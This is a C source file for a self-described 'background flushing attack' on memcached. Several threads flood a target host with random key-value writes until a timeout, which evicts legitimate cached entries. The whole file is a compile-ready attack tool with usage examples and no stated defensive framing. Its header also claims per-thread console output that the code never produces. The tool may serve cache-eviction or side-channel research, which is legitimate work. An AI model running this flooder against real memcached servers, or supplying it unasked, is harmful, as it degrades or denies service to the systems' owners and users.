/*
 * background_flush_attacker.c
 * 
 * Multi-threaded background flushing attack on memcached.
 * Uses multiple threads to continuously fill the cache with key-value pairs 
 * of different value sizes concurrently, running for a specified timeout.
 * 
 * WORKFLOW:
 *   1. Create one thread for each value size
 *   2. Each thread continuously inserts random key-value pairs with its assigned value size
 *   3. All threads run concurrently until timeout is reached
 * 
 * USAGE:
 *   ./background_flush_attacker <timeout_seconds> [host] [port]
 * 
 * PARAMETERS:
 *   timeout_seconds - How long to run the attack (in seconds)
 *   host            - Memcached server hostname (default: localhost)
 *   port            - Memcached server port (default: 11211)
 * 
 * CONFIGURATION (MACROS):
 *   TARGET_KEY_SIZE - Size of keys in bytes
 *   VALUE_SIZES[]   - Array of value sizes to cycle through
 * 
 * EXAMPLES:
 *   ./background_flush_attacker 60
 *   ./background_flush_attacker 120 localhost 11211
 * 
 * OUTPUT:
 *   - Console reports of flushing activity per thread
 * 
 * COMPILATION:
 *   gcc -Wall -o background_flush_attacker background_flush_attacker.c -lmemcached -lrt -lpthread
 */

#define _POSIX_C_SOURCE 199309L
#define _DEFAULT_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <time.h>
#include <signal.h>
#include <pthread.h>
#include <libmemcached/memcached.h>

// ==================== CONFIGURATION ====================
//#define TARGET_KEY_SIZE 128         // Size of keys in bytes
//static const size_t VALUE_SIZES[] = {1,100,130,200,400,500};
//static const size_t VALUE_SIZES[] = {1,400,500};

#define TARGET_KEY_SIZE 16         // Size of keys in bytes
//static const size_t VALUE_SIZES[] = {1,50,200,400,500};
static const size_t VALUE_SIZES[] = {400,500};

#define NUM_VALUE_SIZES (sizeof(VALUE_SIZES) / sizeof(VALUE_SIZES[0]))
// =======================================================

#define MAX_KEY_SIZE 250
#define MAX_VALUE_SIZE 1024 * 1024  // 1MB
#define INSERTS_PER_BATCH 1000       // Number of inserts per batch

volatile sig_atomic_t keep_running = 1;
static double end_time_global = 0;

// Thread arguments structure
typedef struct {
    char *host;
    int port;
    size_t value_size;
    int thread_id;
} thread_args_t;

void signal_handler(int signum) {
    keep_running = 0;
}

// Get current time in seconds (double precision)
double get_time_sec() {
    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    return ts.tv_sec + ts.tv_nsec / 1e9;
}

// Generate random alphanumeric string (thread-safe with seed parameter)
static void generate_random_string(char *str, size_t length, unsigned int *seed) {
    static const char charset[] = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    for (size_t i = 0; i < length - 1; i++) {
        str[i] = charset[rand_r(seed) % (sizeof(charset) - 1)];
    }
    str[length - 1] = '\0';
}

// Thread function for inserting random key-value pairs
void* insert_thread(void *arg) {
    thread_args_t *args = (thread_args_t *)arg;
    unsigned int seed = time(NULL) ^ (args->thread_id << 16);
    
    // Create memcached connection for this thread
    memcached_st *memc = memcached_create(NULL);
    if (!memc) {
        return NULL;
    }
    
    memcached_return_t rc;
    memcached_server_st *servers = memcached_server_list_append(NULL, args->host, args->port, &rc);
    rc = memcached_server_push(memc, servers);
    memcached_server_list_free(servers);
    
    if (rc != MEMCACHED_SUCCESS) {
        memcached_free(memc);
        return NULL;
    }
    
    // Allocate buffers
    char *key = malloc(TARGET_KEY_SIZE + 1);
    char *value = malloc(args->value_size);
    
    if (!key || !value) {
        free(key);
        free(value);
        memcached_free(memc);
        return NULL;
    }
    
    int total_inserts = 0;
    int batch_count = 0;
    
    // Insert loop until timeout
    while (keep_running && get_time_sec() < end_time_global) {
        batch_count++;
        int successful = 0;
        
        for (int i = 0; i < INSERTS_PER_BATCH && keep_running && get_time_sec() < end_time_global; i++) {
            generate_random_string(key, TARGET_KEY_SIZE + 1, &seed);
            generate_random_string(value, args->value_size, &seed);
            
            rc = memcached_set(memc, key, TARGET_KEY_SIZE, value, args->value_size,
                              (time_t)0, (uint32_t)0);
            
            if (rc == MEMCACHED_SUCCESS) {
                successful++;
            }
        }
        
        total_inserts += successful;
    }
    
    // Cleanup
    free(key);
    free(value);
    memcached_free(memc);
    
    return NULL;
}

int main(int argc, char *argv[]) {
    if (argc < 2) {
        fprintf(stderr, "Usage: %s <timeout_seconds> [host] [port]\n", argv[0]);
        fprintf(stderr, "\nExamples:\n");
        fprintf(stderr, "  %s 60\n", argv[0]);
        fprintf(stderr, "  %s 120 localhost 11211\n", argv[0]);
        return 1;
    }
    
    int timeout_seconds = atoi(argv[1]);
    char *host = (argc >= 3) ? argv[2] : "localhost";
    int port = (argc >= 4) ? atoi(argv[3]) : 11211;
    
    // Validate timeout
    if (timeout_seconds <= 0) {
        fprintf(stderr, "Invalid timeout. Must be a positive integer.\n");
        return 1;
    }
    
    // Setup signal handler
    signal(SIGINT, signal_handler);
    signal(SIGTERM, signal_handler);
    
    double start_time = get_time_sec();
    end_time_global = start_time + timeout_seconds;
    
    // Create threads - one for each value size
    pthread_t threads[NUM_VALUE_SIZES];
    thread_args_t thread_args[NUM_VALUE_SIZES];
    
    for (size_t i = 0; i < NUM_VALUE_SIZES; i++) {
        thread_args[i].host = host;
        thread_args[i].port = port;
        thread_args[i].value_size = VALUE_SIZES[i];
        thread_args[i].thread_id = i;
        
        if (pthread_create(&threads[i], NULL, insert_thread, &thread_args[i]) != 0) {
            keep_running = 0;
            // Wait for any already created threads
            for (size_t j = 0; j < i; j++) {
                pthread_join(threads[j], NULL);
            }
            return 1;
        }
    }
    
    // Wait for all threads to complete
    for (size_t i = 0; i < NUM_VALUE_SIZES; i++) {
        pthread_join(threads[i], NULL);
    }
    
    return 0;
}
